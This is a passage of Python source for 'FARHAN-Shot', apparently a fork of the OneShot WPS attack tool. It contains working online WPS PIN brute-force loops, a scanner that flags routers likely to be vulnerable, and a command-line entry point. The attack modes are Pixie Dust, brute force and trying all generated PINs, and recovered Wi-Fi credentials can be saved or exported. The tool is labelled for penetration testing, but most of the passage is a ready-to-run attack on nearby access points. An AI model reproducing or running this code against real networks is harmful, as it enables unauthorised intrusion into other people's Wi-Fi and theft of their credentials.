                print(f'{err} Pixie Dust data incomplete -- missing: {", ".join(missing)}')
                if last_m < 4:
                    print(f'{warn} Handshake only reached M{last_m}. Need M4 for E-Hash1/E-Hash2.')
                    print(f'{info} Causes: AP rate-limiting, weak signal, or WPS lockout.')
                    print(f'{info} Try: move closer to AP, wait, or use --timeout 60')
                else:
                    print(f'{info} Handshake reached M{last_m}. Run -v for full wpa_supplicant output.')
                return False
        else:
            if store_pin_on_fail:
                self.__savePin(bssid, pin)
            return False

    def __first_half_bruteforce(self, bssid, f_half, delay=None):
        checksum       = self.generator.checksum
        wps_fail_streak = 0
        while int(f_half) < 10000:
            t   = int(f_half + '000')
            pin = '{}000{}'.format(f_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.isFirstHalfValid():
                print(f'{ok} First half found: {f_half}')
                return f_half
            elif self.connection_status.status == 'WPS_FAIL':
                wps_fail_streak += 1
                print(f'{err} WPS failure #{wps_fail_streak}')
                if wps_fail_streak >= 3:
                    wps_fail_streak = 0
                    f_half = str(int(f_half) + 1).zfill(4)
                    self.bruteforce.registerAttempt(f_half)
                if delay:
                    time.sleep(delay)
                continue
            wps_fail_streak = 0
            f_half = str(int(f_half) + 1).zfill(4)
            self.bruteforce.registerAttempt(f_half)
            if delay:
                time.sleep(delay)
        print(f'{err} First half exhausted without success')
        return False

    def __second_half_bruteforce(self, bssid, f_half, s_half, delay=None):
        checksum       = self.generator.checksum
        wps_fail_streak = 0
        while int(s_half) < 1000:
            t   = int(f_half + s_half)
            pin = '{}{}{}'.format(f_half, s_half, checksum(t))
            self.single_connection(bssid, pin)
            if self.connection_status.last_m_message > 6:
                return pin
            elif self.connection_status.status == 'WPS_FAIL':
                wps_fail_streak += 1
                print(f'{err} WPS failure #{wps_fail_streak}')
                if wps_fail_streak >= 3:
                    wps_fail_streak = 0
                    s_half = str(int(s_half) + 1).zfill(3)
                    self.bruteforce.registerAttempt(f_half + s_half)
                if delay:
                    time.sleep(delay)
                continue
            wps_fail_streak = 0
            s_half = str(int(s_half) + 1).zfill(3)
            self.bruteforce.registerAttempt(f_half + s_half)
            if delay:
                time.sleep(delay)
        return False

    def smart_bruteforce(self, bssid, start_pin=None, delay=None):
        if (not start_pin) or (len(start_pin) < 4):
            try:
                filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
                with open(filename, 'r') as file:
                    if input('[?] Restore previous session for {}? [n/Y] '.format(bssid)).lower() != 'n':
                        mask = file.readline().strip()
                    else:
                        raise FileNotFoundError
            except FileNotFoundError:
                mask = '0000'
        else:
            mask = start_pin[:7]

        try:
            self.bruteforce      = BruteforceStatus()
            self.bruteforce.mask = mask
            if len(mask) == 4:
                f_half = self.__first_half_bruteforce(bssid, mask, delay)
                if f_half and (self.connection_status.status != 'GOT_PSK'):
                    self.__second_half_bruteforce(bssid, f_half, '001', delay)
            elif len(mask) == 7:
                f_half = mask[:4]
                s_half = mask[4:]
                self.__second_half_bruteforce(bssid, f_half, s_half, delay)
            raise KeyboardInterrupt
        except KeyboardInterrupt:
            print("\nAborting...")
            filename = self.sessions_dir + '{}.run'.format(bssid.replace(':', '').upper())
            with open(filename, 'w') as file:
                file.write(self.bruteforce.mask)
            print(f'[i] Session saved: {filename}')
            # Check loop flag safely
            if getattr(globals().get('args'), 'loop', False):
                raise KeyboardInterrupt

    def cleanup(self):
        try:
            if hasattr(self, 'retsock') and self.retsock:
                self.retsock.close()
        except Exception:
            pass
        try:
            if hasattr(self, 'wpas') and self.wpas:
                self.wpas.terminate()
                try:
                    self.wpas.wait(timeout=3)
                except Exception:
                    self.wpas.kill()
        except Exception:
            pass
        for f in (getattr(self, 'res_socket_file', None),
                  getattr(self, 'tempconf', None)):
            if f and os.path.exists(f):
                try:
                    os.remove(f)
                except Exception:
                    pass
        tempdir = getattr(self, 'tempdir', None)
        if tempdir and os.path.exists(tempdir):
            try:
                shutil.rmtree(tempdir, ignore_errors=True)
            except Exception:
                pass

    def __del__(self):
        pass


# -- Wi-Fi scanner ----------------------------------------------------------------
class WiFiScanner:
    def __init__(self, interface, vuln_list=None, channel_filter=None):
        self.interface      = interface
        self.vuln_list      = vuln_list
        self.channel_filter = channel_filter  # int or None

        reports_fname = os.path.dirname(os.path.realpath(__file__)) + '/reports/stored.csv'
        try:
            with open(reports_fname, 'r', newline='', encoding='utf-8', errors='replace') as file:
                csvReader = csv.reader(file, delimiter=';', quoting=csv.QUOTE_ALL)
                next(csvReader)  # skip header
                self.stored = [(row[1], row[2]) for row in csvReader if len(row) >= 3]
        except (FileNotFoundError, StopIteration):
            self.stored = []

    def iw_scanner(self) -> Dict[int, dict]:
        """Parse iw scan output into a structured network list."""

        def handle_network(line, result, networks):
            networks.append({
                'Security type': 'Unknown',
                'WPS': False, 'WPS locked': False, 'WPS2': False,
                'WPA3': False, 'Model': '', 'Model number': '',
                'Device name': '', 'Manufacturer': '', 'Serial': '',
                'ESSID': '', 'Level': -100, 'Channel': 0,
                'Band': '', 'Freq': 0,
            })
            networks[-1]['BSSID'] = result.group(1).upper()

        def handle_essid(line, result, networks):
            if not networks:
                return
            try:
                d = result.group(1)
                networks[-1]['ESSID'] = codecs.decode(
                    d, 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['ESSID'] = result.group(1) if result.group(1) else ''

        def handle_level(line, result, networks):
            if not networks:
                return
            try:
                networks[-1]['Level'] = int(float(result.group(1)))
            except (ValueError, TypeError):
                pass

        def handle_securityType(line, result, networks):
            if not networks:
                return
            sec = networks[-1]['Security type']
            if result.group(1) == 'capability':
                sec = 'WEP' if 'Privacy' in result.group(2) else 'Open'
            elif sec == 'WEP':
                if result.group(1) == 'RSN':   sec = 'WPA2'
                elif result.group(1) == 'WPA':  sec = 'WPA'
            elif sec == 'WPA':
                if result.group(1) == 'RSN':   sec = 'WPA/WPA2'
            elif sec == 'WPA2':
                if result.group(1) == 'WPA':   sec = 'WPA/WPA2'
            networks[-1]['Security type'] = sec

        def handle_wps(line, result, networks):
            if networks:
                networks[-1]['WPS'] = result.group(1)

        def handle_wpsLocked(line, result, networks):
            if networks and int(result.group(1), 16):
                networks[-1]['WPS locked'] = True

        def handle_model(line, result, networks):
            if not networks:
                return
            try:
                networks[-1]['Model'] = codecs.decode(
                    result.group(1), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Model'] = result.group(1)

        def handle_modelNumber(line, result, networks):
            if not networks:
                return
            try:
                networks[-1]['Model number'] = codecs.decode(
                    result.group(1), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Model number'] = result.group(1)

        def handle_deviceName(line, result, networks):
            if not networks:
                return
            try:
                networks[-1]['Device name'] = codecs.decode(
                    result.group(1), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Device name'] = result.group(1)

        def handle_manufacturer(line, result, networks):
            if not networks:
                return
            try:
                networks[-1]['Manufacturer'] = codecs.decode(
                    result.group(1).strip(), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
            except Exception:
                networks[-1]['Manufacturer'] = result.group(1).strip()

        def handle_serial(line, result, networks):
            if networks:
                networks[-1]['Serial'] = result.group(1).strip()

        def handle_freq(line, result, networks):
            if not networks:
                return
            try:
                freq = int(result.group(1))
                networks[-1]['Freq'] = freq
                if 2412 <= freq <= 2484:
                    ch = (freq - 2412) // 5 + 1
                    if freq == 2484:
                        ch = 14
                    networks[-1]['Channel'] = ch
                    networks[-1]['Band'] = '2.4G'
                elif 5160 <= freq <= 5885:
                    networks[-1]['Channel'] = (freq - 5000) // 5
                    networks[-1]['Band'] = '5G'
                elif 5925 <= freq <= 7125:
                    networks[-1]['Channel'] = (freq - 5950) // 5
                    networks[-1]['Band'] = '6G'
                else:
                    networks[-1]['Channel'] = 0
                    networks[-1]['Band'] = '?'
            except (ValueError, TypeError):
                pass

        def handle_wpsv2(line, result, networks):
            if networks:
                networks[-1]['WPS2'] = True

        def handle_wpa3(line, result, networks):
            if not networks:
                return
            suites = result.group(1).upper()
            if 'SAE' in suites:
                sec = networks[-1]['Security type']
                if sec not in ('WPA3', 'WPA2/WPA3'):
                    networks[-1]['Security type'] = (
                        'WPA3' if sec in ('Unknown', 'Open') else 'WPA2/WPA3')
                networks[-1]['WPA3'] = True

        cmd  = 'iw dev {} scan'.format(self.interface)
        proc = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                              stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        lines    = proc.stdout.splitlines()
        networks = []

        matchers = {
            re.compile(r'BSS (\S+)( )?\(on \w+\)'):              handle_network,
            re.compile(r'SSID: (.*)'):                             handle_essid,
            re.compile(r'signal: ([+-]?([0-9]*[.])?[0-9]+) dBm'): handle_level,
            re.compile(r'(capability): (.+)'):                     handle_securityType,
            re.compile(r'(RSN):\t [*] Version: (\d+)'):           handle_securityType,
            re.compile(r'(WPA):\t [*] Version: (\d+)'):           handle_securityType,
            re.compile(r'WPS:\t [*] Version: (([0-9]*[.])?[0-9]+)'): handle_wps,
            re.compile(r' [*] AP setup locked: (0x[0-9]+)'):      handle_wpsLocked,
            re.compile(r' [*] Model: (.*)'):                       handle_model,
            re.compile(r' [*] Model Number: (.*)'):                handle_modelNumber,
            re.compile(r' [*] Device name: (.*)'):                 handle_deviceName,
            re.compile(r' [*] Manufacturer: (.*)'):                handle_manufacturer,
            re.compile(r' [*] Serial Number: (.*)'):               handle_serial,
            re.compile(r'freq: (\d+)'):                            handle_freq,
            re.compile(r' [*] Version2: (\S+)'):                   handle_wpsv2,
            re.compile(r'.*Authentication suites: (.*)'):          handle_wpa3,
        }

        for line in lines:
            if line.startswith('command failed:'):
                print(f'{err} iw scan error: {line}')
                return False
            line = line.strip('\t')
            for regexp, handler in matchers.items():
                res = re.match(regexp, line)
                if res:
                    handler(line, res, networks)
                    break

        # Filter: WPS only
        networks = [x for x in networks if bool(x['WPS'])]

        # Filter: optional channel
        if self.channel_filter:
            networks = [x for x in networks if x['Channel'] == self.channel_filter]

        if not networks:
            return False

        networks.sort(key=lambda x: x['Level'], reverse=True)
        return {(i + 1): n for i, n in enumerate(networks)}

    def prompt_network(self) -> Tuple[str, str]:
        os.system('clear')
        print(_load_banner())

        networks = self.iw_scanner()
        if not networks:
            print(f'{err} No WPS networks found.')
            print(f'{info} Tips: toggle Wi-Fi off/on, enable hotspot, check location is on.')
            for i in range(4, -1, -1):
                sys.stdout.write(f'\r{info} Re-scanning in [{i+1}]s...  ')
                sys.stdout.flush()
                time.sleep(1)
            print()
            return self.prompt_network()

        self._print_network_table(networks)

        while True:
            try:
                networkNo = input(f'\n{ask} Select target number (Enter/r = refresh): ')
                if networkNo.lower() in ('r', '0', ''):
                    return self.prompt_network()
                elif int(networkNo) in networks:
                    net = networks[int(networkNo)]
                    return net['BSSID'], net.get('ESSID', '')
                else:
                    raise IndexError
            except (ValueError, IndexError):
                print(f'{err} Invalid selection')

    def _print_network_table(self, network_list: Dict):
        """Print a formatted and color-coded scan table."""

        def truncate(s, length, postfix='...'):
            if len(s) > length:
                return s[:length - len(postfix)] + postfix
            return s

        def colored(text, color=None):
            _map = {
                'green':  '\033[92m', 'red':    '\033[91m',
                'yellow': '\033[93m', 'cyan':   '\033[96m',
                'white':  '\033[97m',
            }
            if _USE_COLOR and color and color in _map:
                return '{}{}\033[00m'.format(_map[color], text)
            return text

        gen = WPSpin()

        print('\nLegend: {} {} {} {}'.format(
            colored('Likely vulnerable', 'green'),
            colored('WPS locked / WPA3', 'red'),
            colored('Already cracked',   'yellow'),
            colored('Algorithm known',   'cyan'),
        ))
        print('{:<4} {:<18} {:<25} {:<11} {:<9} {:<6} {:<7} {:<}'.format(
            '#', 'BSSID', 'ESSID', 'Security', 'Ch/Band', 'Signal', 'Sig', 'Vendor / Model'))
        print('-' * 105)

        items = list(network_list.items())
        if getattr(globals().get('args'), 'reverse_scan', False):
            items = items[::-1]

        for n, network in items:
            number    = f'{n}|'
            model_str = '{} {}'.format(network['Model'], network['Model number']).strip()
            essid     = truncate(network['ESSID'], 25)

            ch_band = 'ch{} {}'.format(network['Channel'], network['Band']) if network['Channel'] else '?'
            vendor   = network['Manufacturer'] or _get_vendor(network['BSSID'])
            vm       = (vendor + ' ' + model_str).strip() or truncate(network['Device name'], 40)

            wps_tag = ''
            if network['WPS']:
                wps_tag = '[WPS{}{}]'.format(
                    network['WPS'], '.2' if network['WPS2'] else '')
            if network['WPA3']:
                wps_tag += '[WPA3]'

            sig_bar = _signal_bar(network['Level'])
            sec_field = network['Security type'] + wps_tag

            line = '{:<4} {:<18} {:<25} {:<11} {:<9} {:<6} {} {:<}'.format(
                number, network['BSSID'], essid,
                sec_field, ch_band, network['Level'],
                sig_bar, truncate(vm, 36))

            suggested    = gen._suggest(network['BSSID'])
            gen.algos['pinGeneric']['static'].clear()
            generic_only = set(suggested).issubset({'pin24', 'pin28', 'pin32'})
            has_specific = bool(suggested) and not generic_only
            model_vuln   = bool(self.vuln_list and model_str and model_str in self.vuln_list)

            if (network['BSSID'], network['ESSID']) in self.stored:
                print(colored(line, 'yellow'))
            elif network['WPS locked'] or network['WPA3']:
                print(colored(line, 'red'))
            elif model_vuln or (has_specific and not network['WPS2']):
                print(colored(line, 'green'))
            elif has_specific:
                print(colored(line, 'cyan'))
            else:
                print(line)

        print('-' * 105)
        print(f'{info} Total WPS networks: {len(network_list)}')

    def scan_only(self):
        """Scan and print results without prompting for a target."""
        networks = self.iw_scanner()
        if not networks:
            print(f'{err} No WPS networks found.')
            return
        self._print_network_table(networks)


# -- Interface helpers ---------------------------------------------------------
def ifaceUp(iface, down=False):
    action = 'down' if down else 'up'
    cmd = 'ip link set {} {}'.format(iface, action)
    res = subprocess.run(cmd, shell=True, stdout=sys.stdout, stderr=sys.stdout)
    return res.returncode == 0


def die(msg):
    sys.stderr.write(f'{red}[!]{reset} {msg}\n')
    sys.exit(1)


def usage():
    return """
FARHAN-Shot v2.1.0 -- Advanced WPS Penetration Testing Tool
Based on OneShot 0.0.2 (c) 2017 rofl0r | Enhanced by Gtajisan

%(prog)s <arguments>

Required arguments:
    -i, --interface=<wlan0>  : Name of the wireless interface to use
                               (auto-detected if omitted)

Attack modes:
    -K, --pixie-dust         : Pixie Dust attack (offline PIN crack)
    -B, --bruteforce         : Online WPS PIN bruteforce (Reaver-style)
    --pbc                    : WPS push-button connect

Target:
    -b, --bssid=<mac>        : Target AP BSSID (skip scan)
    --ssid=<name>            : Target AP SSID (informational)

PIN options:
    -p, --pin=<pin>          : Use a specific PIN
    --all-pins               : Try ALL generated PINs (not just suggested)

Scan options:
    --scan-only              : Show scan results and exit
    --channel=<n>            : Filter scan to a specific channel
    -r, --reverse-scan       : Reverse network list order

Pixie Dust options:
    -F, --pixie-force        : Run pixiewps with --force (full range)
    -X, --show-pixie-cmd     : Print pixiewps command to stdout

Output:
    -w, --write              : Save credentials to reports/stored.{txt,csv}
    -o, --output=<file.json> : Export cracked credentials to JSON file
    --no-color               : Disable colored output (useful for logging)

Advanced:
    -d, --delay=<n>          : Delay between PIN attempts in seconds [0]
    -l, --loop               : Loop: return to scan after each attempt
    --timeout=<seconds>      : Per-connection WPS timeout [30]
    --iface-down             : Bring interface down when finished
    --mtk-wifi               : Activate MediaTek Wi-Fi driver (SoC devices)
    -v, --verbose            : Show raw wpa_supplicant debug output

Example:
    %(prog)s -i wlan0 -K                             # Pixie Dust on all APs
    %(prog)s -i wlan0 -b AA:BB:CC:DD:EE:FF -K       # Pixie Dust on specific AP
    %(prog)s -i wlan0 -B -d 1                        # Bruteforce with 1s delay
    %(prog)s -i wlan0 --scan-only                    # Scan and show APs
"""


# -- Entry point ------------------------------------------------------------------
if __name__ == '__main__':
    _verify_banner_integrity()

    import argparse

    parser = argparse.ArgumentParser(
        description='FARHAN-Shot v2.1.0 -- Advanced WPS Pen-Testing Tool',
        epilog='Example: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K',
        formatter_class=argparse.RawTextHelpFormatter
    )

    # Interface
    parser.add_argument('-i', '--interface', type=str,
                        help='Wireless interface name (auto-detected if omitted)')
    # Target
    parser.add_argument('-b', '--bssid',   type=str, help='BSSID of the target AP')
    parser.add_argument('--ssid',          type=str, help='SSID of the target AP (informational)')
    # PIN
    parser.add_argument('-p', '--pin',     type=str,
                        help='Use the specified pin (4 or 8 digits)')
    parser.add_argument('--all-pins',      action='store_true',
                        help='Try ALL generated PINs for this BSSID, not only suggested ones')
    # Attack modes
    parser.add_argument('-K', '--pixie-dust',        action='store_true', help='Run Pixie Dust attack')
    parser.add_argument('-F', '--pixie-force',       action='store_true', help='pixiewps --force (full range)')
    parser.add_argument('-X', '--show-pixie-cmd',    action='store_true', help='Print pixiewps command')
    parser.add_argument('-B', '--bruteforce',        action='store_true', help='Online PIN bruteforce')
    parser.add_argument('--pbc', '--push-button-connect', action='store_true', help='WPS push-button')
    # Scan
    parser.add_argument('--scan-only',     action='store_true', help='Scan and print results, then exit')
    parser.add_argument('--channel',       type=int, metavar='<n>',
                        help='Filter scan to a specific channel')
    parser.add_argument('-r', '--reverse-scan', action='store_true',
                        help='Reverse order of network list')
    # Output
    parser.add_argument('-w', '--write',   action='store_true',
                        help='Save credentials to file on success')
    parser.add_argument('-o', '--output',  type=str, metavar='<file.json>',
                        help='Export cracked credentials to a JSON file')
    parser.add_argument('--no-color',      action='store_true',
                        help='Disable ANSI color output')
    # Advanced
    parser.add_argument('-d', '--delay',   type=float, help='Delay between PIN attempts [0]')
    parser.add_argument('--timeout',       type=int, default=30, metavar='<seconds>',
                        help='Per-connection WPS handshake timeout [30]')
    parser.add_argument('--vuln-list',     type=str,
                        default=os.path.dirname(os.path.realpath(__file__)) + '/vulnwsc.txt',
                        help='Custom vulnerable device list file')
    parser.add_argument('-l', '--loop',    action='store_true',
                        help='Return to scan after each attempt')
    parser.add_argument('--iface-down',    action='store_true',
                        help='Bring interface down when done')
    parser.add_argument('--mtk-wifi',      action='store_true',
                        help='Activate MediaTek Wi-Fi driver (for MediaTek SoC devices)')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Verbose wpa_supplicant output')

    args = parser.parse_args()

    # Apply --no-color globally, then rebuild indicators to match
    if args.no_color:
        _USE_COLOR = False
    _rebuild_indicators()

    if sys.hexversion < 0x03060F0:
        die("Python 3.6 or above is required")
    if os.getuid() != 0:
        die("Root access required -- run with sudo")

    # Auto-detect interface if not specified
    if not args.interface:
        detected = _detect_interface()
        if detected:
            print(f'{info} Auto-detected interface: {detected}')
            args.interface = detected
        else:
            die("No wireless interface found. Specify one with -i wlan0")

    if args.mtk_wifi:
        wmtWifi_device = Path("/dev/wmtWifi")
        if not wmtWifi_device.is_char_device():
            die("--mtk-wifi: /dev/wmtWifi not found or not a character device")
        wmtWifi_device.chmod(0o644)
        wmtWifi_device.write_text("1")

    if not ifaceUp(args.interface):
        die('Failed to bring up interface "{}"\n'
            'Check the name is correct or run: ip link set {} up'.format(
                args.interface, args.interface))

    if _check_nm_running():
        print(f'{warn} NetworkManager is running and may interfere with wpa_supplicant.')
        print(f'{info} Suppress with: sudo systemctl stop NetworkManager')
        print()

    # -- Scan-only mode -----------------------------------------------------------
    if args.scan_only:
        try:
            vuln_list = []
            with open(args.vuln_list, 'r', encoding='utf-8') as f:
                vuln_list = f.read().splitlines()
        except FileNotFoundError:
            pass
        scanner = WiFiScanner(args.interface, vuln_list,
                              channel_filter=getattr(args, 'channel', None))
        os.system('clear')
        print(_load_banner())
        scanner.scan_only()
        sys.exit(0)

    # -- Main attack loop ---------------------------------------------------------
    while True:
        android_network = AndroidNetwork()
        try:
            if isAndroid():
                android_network.storeAlwaysScanState()
                android_network.disableWifi()

            if args.pbc:
                companion = Companion(args.interface, args.write, print_debug=args.verbose)
                companion.single_connection(pbc_mode=True, output_file=getattr(args, 'output', None))
            else:
                # Resolve BSSID via scan BEFORE starting Companion / wpa_supplicant
                if not args.bssid:
                    try:
                        vuln_list = []
                        with open(args.vuln_list, 'r', encoding='utf-8') as f:
                            vuln_list = f.read().splitlines()
                    except FileNotFoundError:
                        pass
                    scanner = WiFiScanner(args.interface, vuln_list,
                                          channel_filter=getattr(args, 'channel', None))
                    if not args.loop:
                        print(f'{info} No BSSID specified -- scanning for WPS networks...')
                    network_info = scanner.prompt_network()
                    if network_info:
                        args.bssid = network_info[0]
                        args.ssid  = network_info[1] if len(network_info) > 1 else None
                    else:
                        if not args.loop:
                            break
                        else:
                            args.bssid = None
                            continue

                if args.bssid:
                    companion = Companion(args.interface, args.write, print_debug=args.verbose)

                    # --all-pins: iterate all generated PINs in order
                    if getattr(args, 'all_pins', False) and args.pixie_dust is False and args.bruteforce is False:
                        gen      = WPSpin()
                        all_pins = gen.getList(args.bssid)
                        print(f'{info} --all-pins mode: trying {len(all_pins)} PINs for {args.bssid}')
                        success  = False
                        for p in all_pins:
                            if companion.single_connection(
                                    bssid=args.bssid, ssid=args.ssid,
                                    pin=p, pixiemode=False,
                                    output_file=getattr(args, 'output', None)):
                                success = True
                                break
                            if args.delay:
                                time.sleep(args.delay)
                        if not success:
                            print(f'{warn} All {len(all_pins)} PINs exhausted without success.')

                    elif args.bruteforce:
                        companion.smart_bruteforce(args.bssid, args.pin, args.delay)
                    else:
                        companion.single_connection(
                            bssid=args.bssid,
                            ssid=getattr(args, 'ssid', None),
                            pin=args.pin,
                            pixiemode=args.pixie_dust,
                            showpixiecmd=args.show_pixie_cmd,
                            pixieforce=args.pixie_force,
                            output_file=getattr(args, 'output', None)
                        )

            if not args.loop:
                break
            else:
                args.bssid = None

        except KeyboardInterrupt:
            if args.loop:
                if input(f"\n{ask} Exit? [N/y] ").lower() == 'y':
                    print(f"\n{info} Exiting...")
                    break
                else:
                    args.bssid = None
            else:
                print(f"\n{info} Aborted.")
                break
        finally:
            if isAndroid():
                android_network.enableWifi()

    if args.iface_down:
        ifaceUp(args.interface, down=True)

    if args.mtk_wifi:
        Path("/dev/wmtWifi").write_text("0")
